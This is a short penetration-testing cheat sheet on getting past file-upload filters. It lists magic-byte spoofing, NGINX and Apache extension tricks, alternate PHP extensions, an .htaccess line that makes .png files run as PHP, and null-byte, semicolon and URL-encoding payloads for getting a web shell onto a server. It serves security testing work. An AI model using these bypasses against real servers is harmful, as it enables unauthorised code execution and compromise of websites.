# File Upload 

## Bypasses

Setup file *Magic Bytes* in order to bypass file type checking:

```
hexeditor -b filename 
```

Useful resource: [File Signatures](https://en.wikipedia.org/wiki/List_of_file_signatures) 

Exploit NGINX virtual directories forcing it to interpet images as PHP (on older version of PHP) - [see there](https://security.stackexchange.com/questions/90968/arbitrary-file-upload-serve-jpg-as-php/90969#90969):

```
/shell.jpg/shell.php
```

Exploit Apache mod_mime extension to force it to interpet images as php (on older version of php) - [see there](https://security.stackexchange.com/questions/90968/arbitrary-file-upload-serve-jpg-as-php/90969#90969):

```
/shell.php.jpg
```

Test multiple PHP extension when .php is not interpeted:

```
phtml
php
php3
php4
php5
php7
php8
phar
... # Consider using a wordlist
```

If there are insufficient restrictions on the file upload, but some principal extensions are anyway blocked (ex: php), try overwriting the WebServer configuration in order to bypass the restrictions:

```
# .htaccess - Run .png as php files
AddHandler application/x-httpd-php .png
```

For IIS, the config file is `web.config`.

Other  bypasses:

```
exploit.php%00.png # Use null bytes to break parsing

exploit.asp;.jpg  # Use semicolon

exploit.php. # trailing chars such as whitespaces or dot

exploit%2Ephp # URL encode dot and slashes - Try also to double URL encode

`xC0 x2E`, `xC4 xAE` or `xC0 xAE` may be translated to `x2E`
```
